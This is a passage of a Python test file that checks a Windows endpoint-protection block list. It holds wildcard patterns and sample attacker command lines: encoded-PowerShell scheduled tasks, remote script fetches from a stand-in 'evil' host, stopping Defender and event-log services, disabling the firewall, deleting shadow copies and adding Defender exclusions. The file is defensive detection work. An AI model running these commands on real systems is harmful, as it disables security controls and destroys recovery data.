        assert wc(r"*\temp\*", cmd), cmd
    assert not wc(r"*\temp\*", r"rundll32 C:\Program Files\App\a.dll,Entry")

    schtasks_values = {r["value"].lower() for r in pc_blocks
                       if r["target"].lower() == "schtasks.exe"}
    assert r"*\temp\*" in schtasks_values
    assert r"*\windows\temp\*" not in schtasks_values
    assert r"* /create*p*w*sh*-enc*" in schtasks_values
    assert r"* /create*mshta*" in schtasks_values
    for cmd in (
        r'schtasks /create /tn Upd /tr "powershell.exe -w hidden -enc SQBFAF"',
        r'schtasks /create /tn Upd /tr "pwsh -enc SQBFAF"',
    ):
        assert wc(r"* /create*p*w*sh*-enc*", cmd), cmd
    for benign in (
        r'schtasks /create /tn Upd /tr "powershell -File C:\Scripts\upd.ps1"',
        r"schtasks /query /tn Upd",
    ):
        assert not wc(r"* /create*p*w*sh*-enc*", benign), benign
    assert wc(r"* /create*mshta*", r'schtasks /create /tn Upd /tr "mshta C:\x\a.hta"')
    assert not wc(r"* /create*mshta*", r'schtasks /create /tn Upd /tr "notepad.exe"')

    assert ("*", "p*w*sh*.exe", r"*remove-item*software\microsoft\windows defender*") in pc_set
    assert wc(r"*remove-item*software\microsoft\windows defender*",
              r"powershell Remove-Item -Path 'HKLM:\SOFTWARE\Microsoft\Windows Defender' -Recurse")
    for benign in (
        r"powershell Remove-Item C:\ProgramData\Microsoft\Windows Defender\*.log",
        r"powershell Remove-Item C:\Users\bob\Downloads\x.tmp",
        r"powershell Remove-Item HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\App",
    ):
        assert not wc(r"*remove-item*software\microsoft\windows defender*", benign), benign

    # PowerPoint Office child chain parity.
    powerpnt_rows = {(r["target"].lower(), r["value"].lower())
                     for r in pc_blocks if r["caller"].lower() == "powerpnt.exe"}
    for target in ("mshta.exe", "*script.exe", "rundll32.exe", "regsvr32.exe"):
        assert (target, "*") in powerpnt_rows, target
    assert ("notepad.exe", "*") not in powerpnt_rows
    for cmd in (r"powerpnt C:\Windows\Temp\a.hta", r"powerpnt C:\Users\bob\AppData\Local\Temp\a.js"):
        assert wc(r"*\temp\*", cmd)


def test_batch_124_deep_fusion_fp_fix_and_high_confidence_gap_closure() -> None:
    """Round 14: zero-slot service display-name fusion, taskkill dedup, script
    host FP fix, firewall monitor->block promotion and 14 new block rules."""

    def wc(pattern: str, text: str) -> bool:
        p = pattern.lower()
        t = text.lower()
        prev = [False] * (len(t) + 1)
        prev[0] = True
        for pc in p:
            cur = [False] * (len(t) + 1)
            if pc == "*":
                cur[0] = prev[0]
                for j in range(1, len(t) + 1):
                    cur[j] = prev[j] or cur[j - 1]
            else:
                for j in range(1, len(t) + 1):
                    tc = t[j - 1]
                    if prev[j - 1] and (
                        pc == "?" or pc == tc or (pc == "\\" and tc == "/")
                    ):
                        cur[j] = True
            prev = cur
        return prev[len(t)]

    rules = _rules()
    assert len(rules) == 436
    assert sum(1 for r in rules if r["action"] == "block") == 346
    assert sum(1 for r in rules if r["action"] == "monitor") == 90
    normalized = ag.normalize_rules(rules)
    assert len(normalized) == 436
    assert ag.MAX_RULES - len(normalized) == 76
    assert ag.MAX_OWNER_RULES - len(normalized) == 44

    pc_blocks = {
        (r["caller"].lower(), r["target"].lower(), r["value"].lower())
        for r in rules if r["type"] == "process_create" and r["action"] == "block"
    }
    pc_monitors = {
        (r["caller"].lower(), r["target"].lower(), r["value"].lower())
        for r in rules if r["type"] == "process_create" and r["action"] == "monitor"
    }
    pa_blocks = [
        r for r in rules if r["type"] == "process_access" and r["action"] == "block"
    ]

    # 1) Zero-slot process_access fusions: lsa*.exe replaces lsass.exe +
    # lsaiso.exe; *Sense*.exe replaces MsSense.exe + Sense*.exe.
    pa_targets = {r["target"].lower(): r["access_mask"] for r in pa_blocks}
    for old in ("lsass.exe", "lsaiso.exe", "mssense.exe", "sense*.exe"):
        assert old not in pa_targets, old
    assert pa_targets["lsa*.exe"] == rp.PROCESS_STRIP_MASK
    assert pa_targets["*sense*.exe"] == rp.PROCESS_STRIP_MASK
    for name in ("lsass.exe", "lsaiso.exe"):
        assert wc("lsa*.exe", name), name
    assert not wc("lsa*.exe", "notepad.exe")
    for name in ("MsSense.exe", "SenseIR.exe", "SenseCncProxy.exe", "SenseNdr.exe"):
        assert wc("*sense*.exe", name), name
    assert not wc("*sense*.exe", "MsMpEng.exe")

    # 2) Command-line taskkill duplicates for Sense/NisSrv are gone because
    # process_access 0x7B strips PROCESS_TERMINATE for every caller.
    assert not any(r["target"].lower() == "taskkill.exe"
                   and ("sense" in r["value"].lower() or "nissrv" in r["value"].lower())
                   for r in rules if r["type"] == "process_create")

    # 3) Script host remote-URL rule uses *://*: URLs blocked, WSH switches
    # //nologo //B //E:jscript are not false positives.
    assert ("*", "*script.exe", "*://*") in pc_blocks
    assert ("*", "*script.exe", r"*\\*") not in pc_blocks
    for cmd in ("wscript https://evil/a.js", "cscript http://evil/a.vbs",
                "wscript file://server/share/a.js"):
        assert wc("*://*", cmd), cmd
    for benign in (r"cscript //nologo C:\Jobs\a.vbs", r"wscript //B C:\Jobs\a.js",
                   r"cscript //E:jscript C:\Jobs\a.js"):
        assert not wc("*://*", benign), benign

    # 4) Zero-slot service name/display-name fusion: *app*id*, *event*log*,
    # *security*service*, *defend* cover both service names and display names.
    for pattern, positives, negatives in (
        ("*stop*app*id*", ["sc stop AppIDSvc", 'net stop "Application Identity"'],
         ["sc query AppIDSvc", "net start AppIDSvc"]),
        ("*stop-service*app*id*",
         ["Stop-Service -Name AppIDSvc", 'Stop-Service -DisplayName "Application Identity"'],
         ["Get-Service -Name AppIDSvc", "Start-Service AppIDSvc"]),
        ("*stop*event*log*", ["sc stop EventLog", 'net stop "Windows Event Log"'],
         ["sc query EventLog", "net start EventLog"]),
        ("*stop-service*event*log*",
         ["Stop-Service -Name EventLog", 'Stop-Service -DisplayName "Windows Event Log"'],
         ["Get-Service EventLog", "Start-Service EventLog"]),
        ("*stop*security*service*",
         ["sc stop SecurityHealthService", 'net stop "Windows Security Service"'],
         ["sc query SecurityHealthService"]),
        ("*stop-service*security*service*",
         ["Stop-Service -Name SecurityHealthService",
          'Stop-Service -DisplayName "Windows Security Service"'],
         ["Get-Service SecurityHealthService"]),
        ("*stop*defend*", ["sc stop WinDefend", 'net stop "Microsoft Defender Antivirus Service"'],
         ["sc query WinDefend", "net start WinDefend"]),
    ):
        for cmd in positives:
            assert wc(pattern, cmd), (pattern, cmd)
        for cmd in negatives:
            assert not wc(pattern, cmd), (pattern, cmd)
    assert ("*", "sc.exe", "*stop*app*id*") in pc_blocks
    assert ("*", "sc.exe", "*stop*event*log*") in pc_blocks
    assert ("*", "sc.exe", "*stop*security*service*") in pc_blocks
    assert ("*", "net*.exe", "*stop*app*id*") in pc_blocks
    assert ("*", "net*.exe", "*stop*event*log*") in pc_blocks
    assert ("*", "net*.exe", "*stop*security*service*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*app*id*stop*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*event*log*stop*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*security*service*stop*") in pc_blocks
    for old in ("*stop*appidsvc*", "*stop-service*appidsvc*",
                "*stop*eventlog*", "*stop-service*eventlog*",
                "*stop*securityhealthservice*", "*stop-service*securityhealthservice*",
                "*stop*windefend*"):
        assert not any(v == old for _, _, v in pc_blocks), old

    # 5) BFE display-name variants cannot share *bfe*; dedicated rules added.
    for row in (
        ("net*.exe", "*stop*base filtering engine*"),
        ("p*w*sh*.exe", "*stop-service*base filtering engine*"),
        ("p*w*sh*.exe", "*set-service*base filtering engine*stop*"),
    ):
        assert ("*", row[0], row[1]) in pc_blocks, row
    assert wc("*stop*base filtering engine*", 'net stop "Base Filtering Engine"')
    assert wc("*set-service*base filtering engine*stop*",
              'Set-Service -DisplayName "Base Filtering Engine" -Status Stopped')
    assert not wc("*stop*base filtering engine*", "net start BFE")

    # 6) Firewall profile disable promoted from monitor to block.
    assert ("*", "p*w*sh*.exe", "*set-netfirewallprofile*enabled*false*") in pc_blocks
    assert not any(t == "p*w*sh*.exe" and "netfirewallprofile" in v
                   for _, t, v in pc_monitors)
    for cmd in ("Set-NetFirewallProfile -Profile Domain -Enabled False",
                "Set-NetFirewallProfile -Enabled:$false"):
        assert wc("*set-netfirewallprofile*enabled*false*", cmd), cmd
    assert not wc("*set-netfirewallprofile*enabled*false*",
                  "Set-NetFirewallProfile -Enabled True")

    # 7) New high-confidence detections with benign negatives.
    new_checks = (
        ("p*w*sh*.exe", "*win32_shadowcopy*remove-ciminstance*",
         [r"Get-CimInstance Win32_ShadowCopy | Remove-CimInstance"],
         [r"Get-CimInstance Win32_ShadowCopy"]),
        ("wmic.exe", "*subscription*create*",
         [r"wmic /namespace:\\root\subscription path __EventFilter create Name=x",
          r"wmic /namespace:\\root\subscription path CommandLineEventConsumer create Name=x"],
         [r"wmic /namespace:\\root\subscription path __EventFilter get Name"]),
        ("wevtutil.exe", "* /enabled:false*",
         ["wevtutil sl Security /enabled:false"],
         ["wevtutil sl Security /enabled:true"]),
        ("reagentc.exe", "*/disable*",
         ["reagentc /disable"], ["reagentc /enable"]),
        ("p*w*sh*.exe", r"*new-service*binarypathname*\users\*",
         [r"powershell New-Service -Name Evil -BinaryPathName C:\Users\Public\e.exe"],
         [r"powershell New-Service -Name App -BinaryPathName 'C:\Program Files\App\s.exe'"]),
        ("p*w*sh*.exe", r"*new-service*binarypathname*\temp\*",
         [r"powershell New-Service -Name Evil -BinaryPathName C:\Windows\Temp\e.exe"],
         [r"powershell New-Service -Name App -BinaryPathName 'C:\Program Files\App\s.exe'"]),
        ("schtasks.exe", r"* /create*\\*",
         [r"schtasks /create /tn X /tr \\server\share\e.exe"],
         [r"schtasks /create /tn X /tr C:\Program Files\App\e.exe",
          r"schtasks /query /tn X"]),
        ("cmstp.exe", r"*\users\*",
         [r"cmstp /s C:\Users\Public\evil.inf"],
         [r"cmstp /s C:\Program Files\VPN\profile.inf"]),
        ("cmstp.exe", r"*\temp\*",
         [r"cmstp /s C:\Windows\Temp\evil.inf"],
         [r"cmstp /s C:\Program Files\VPN\profile.inf"]),
        ("p*w*sh*.exe", r"*mppreference*exclusion*\programdata*",
         [r"Add-MpPreference -ExclusionPath C:\ProgramData\Evil"],
         [r"Add-MpPreference -ExclusionPath 'C:\Program Files\Corp'"]),
        ("mpcmdrun.exe", "*-removedefinitions*",
         ["MpCmdRun.exe -RemoveDefinitions -All"],
         ["MpCmdRun.exe -Scan -ScanType 1"]),
    )
    for target, pattern, positives, negatives in new_checks:
        assert ("*", target, pattern) in pc_blocks, (target, pattern)
        for cmd in positives:
            assert wc(pattern, cmd), (pattern, cmd)
        for cmd in negatives:
            assert not wc(pattern, cmd), (pattern, cmd)

    # 8) The strict duplicate signature check in the budget test already
    # guarantees no two rules collide after all fusions and additions.
    from collections import Counter
    sig = Counter(
        (r["type"], r["action"], r.get("caller"), r.get("target"),
         r.get("value"), tuple(r.get("operations") or []), r.get("access_mask"))
        for r in rules
    )
    assert not [k for k, count in sig.items() if count > 1]
